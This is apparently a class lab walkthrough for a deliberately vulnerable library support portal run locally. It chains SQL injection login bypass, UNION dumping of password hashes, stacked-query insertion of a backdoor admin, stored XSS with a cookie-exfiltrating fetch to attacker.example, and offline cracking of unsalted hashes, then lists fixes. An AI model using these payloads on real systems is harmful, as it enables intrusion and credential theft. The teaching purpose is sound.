# Walkthrough — the "Médiathèque" support portal

> **Imaginary, didactic scenario.** The application in this repository plays the
> role of the *support portal of the city library of a small town*. A support
> team (the "operators") triages reported incidents. This walkthrough chains the
> vulnerabilities, exactly as presented in class. Everything below is run
> **locally**, against your own instance.

## Cast

| Role | Detail |
|---|---|
| Target | `http://localhost:8080` (this app, default SQLite backend) |
| Initial operator | `operateur@ifapme.be` / `password` (created by the seed) |
| Attacker | anyone who can reach the login page |

## 0. Setup

```bash
make run        # starts the app on http://localhost:8080
sqlite3 data/ticketing.db "SELECT email, password_hash FROM operators;"
# operateur@ifapme.be|5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8
```

> At least one operator must exist for the seed to be skipped. Delete
> `data/ticketing.db` to start fresh and let the app re-create the seeded
> operator.

## 1. Recon

The navigation exposes a technician area at `/tickets` that redirects to
`/login`. We open `http://localhost:8080/login`.

## 2. Bypass the authentication (SQL injection)

In the **email** field, type:

```
' OR '1'='1' --
```

and any password. The query run by the server becomes:

```sql
SELECT ... FROM operators WHERE email = '' OR '1'='1' --' AND password_hash = '...'
```

The condition is always true; we are logged in as the **first operator**
(`operateur@ifapme.be`). Details: [`sql-injection/README.md`](sql-injection/README.md).

> The login field is a plain `type="text"` in this lab so you can paste the
> payload straight in. On a real target it is often `<input type="email">`,
> which the browser blocks — bypass it with DevTools/an intercepting proxy: the
> server still receives whatever you send.

> In a browser you just fill the form. From the command line, remember the form
> also sends a `csrf_token`, so fetch `GET /login` first and reuse the
> `csrf_token` cookie/field.

## 3. Dump another table on screen (UNION injection)

Now that we have an operator session, open `http://localhost:8080/tickets` and
use the **search box** above the list. The search term is concatenated into the
SQL query **and its result is displayed**, so a `UNION SELECT` can pull data
from any table.

The base query returns **9 columns**, so the payload must produce 9 columns too.
Type:

```
%' UNION SELECT 1, 'x', password_hash, email, '', '', 'new', '2026-01-01 00:00:00', '2026-01-01 00:00:00' FROM operators --
```

Each operator now shows up as a ticket whose title is the **password hash** and
whose description is the **email** — every credential in the database, on screen.
Details: [`union-injection/README.md`](union-injection/README.md).

## 4. Add a backdoor administrator (stacked query, SQLite)

Back to the **login** email field, submit:

```
'; INSERT INTO operators(email, first_name, last_name, password_hash, active, created_at)
   VALUES ('evil@example.org','Evil','Admin','c0fa141c657cce66ec88a9a6d56dab84feae35c2301dfed4b240528df8b8d6e1',1,'2026-01-01 00:00:00'); --
```

The login itself answers "invalid credentials" — but the `INSERT` executes.
Verify:

```bash
sqlite3 data/ticketing.db "SELECT email FROM operators;"
# operateur@ifapme.be
# evil@example.org
```

You can now log in normally as `evil@example.org` / `pwned`.

## 5. Plant a stored XSS (stacked query, SQLite)

Same trick, writing a ticket whose title carries a payload:

```
'; INSERT INTO tickets(public_token, title, description, reporter_name, reporter_email, status, created_at, updated_at)
   VALUES ('pwned','<script>alert(document.cookie)</script>','x','','','new','2026-01-01 00:00:00','2026-01-01 00:00:00'); --
```

Open `http://localhost:8080/tickets/pwned`: the script runs in the browser.
Details: [`stored-xss/README.md`](stored-xss/README.md).

## 6. Steal the operator session

Two independent ways, both available here:

**a) Through the XSS (the cookie is not `HttpOnly`).** Plant a payload that
exfiltrates the cookie:

```html
<script>fetch('http://attacker.example/steal?c='+document.cookie)</script>
```

Because the session cookie is **not** `HttpOnly`, `document.cookie` returns
`session_token=<token>`: replay it as an operator.

**b) Off the wire (plain HTTP).** The server speaks **HTTP**, not HTTPS, and the
cookie carries no `Secure` flag. Capture the traffic (e.g. Wireshark on the
loopback interface) while an operator browses, and read the
`Cookie: session_token=...` header of any request — as well as the credentials
in the `POST /login` body.

## 7. Crack a weak password offline

Use the hash dump from step 3 (or `SELECT email, password_hash FROM operators;`)
and recover weak ones with the committed wordlist:

```bash
cd docs/vulnerabilities/unsalted-hashing
./bruteforce.sh 5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8
# Found after 1 attempt(s): password

./bruteforce.sh c0fa141c657cce66ec88a9a6d56dab84feae35c2301dfed4b240528df8b8d6e1
# Found after 11 attempt(s): pwned
```

The script takes the **SHA-256 hash directly** and tries every line of
`wordlist.txt`:

```bash
./bruteforce.sh <sha256-hex> [wordlist]
```

Because the hash is **unsalted and fast**, this is instantaneous for any weak
password — and tools like `hashcat` scale it massively. Details:
[`unsalted-hashing/README.md`](unsalted-hashing/README.md).

## 8. Comment without being logged in

The comment endpoint checks neither the session nor the CSRF token. Log out,
open any ticket URL (`/tickets/<token>`) and use the comment form — or post
directly:

```bash
curl -s -X POST http://localhost:8080/tickets/<token>/comments \
  -d 'author=Anonyme&comment=Commentaire%20inject%C3%A9'
```

No session cookie, no `csrf_token` field. The comment is stored and displayed on
the public ticket page. Details:
[`broken-access-control/README.md`](broken-access-control/README.md).

## 9. Remediation (what the exercise asks you to do)

- **SQL injection** → parameterized statements; never concatenate input.
- **Password storage** → salted, slow KDF (PBKDF2/bcrypt/Argon2id).
- **XSS** → let `html/template` escape; remove `safeHTML`.
- **Session cookies** → set `HttpOnly` (and `Secure` over HTTPS).
- **Access control** → require an operator session and validate the CSRF token
  on every state-changing endpoint.
- **Defense in depth** → least privilege for the DB user, restrict stacked
  statements, add CSP, monitor operator creation.

> ⚠️ On PostgreSQL (non-default backend), the stacked queries of steps 4 and 5
> are rejected: `pgx` prepares the statement and PostgreSQL refuses multiple
> commands. The `SELECT`-based attacks (steps 2 and 3) work there out of the box.
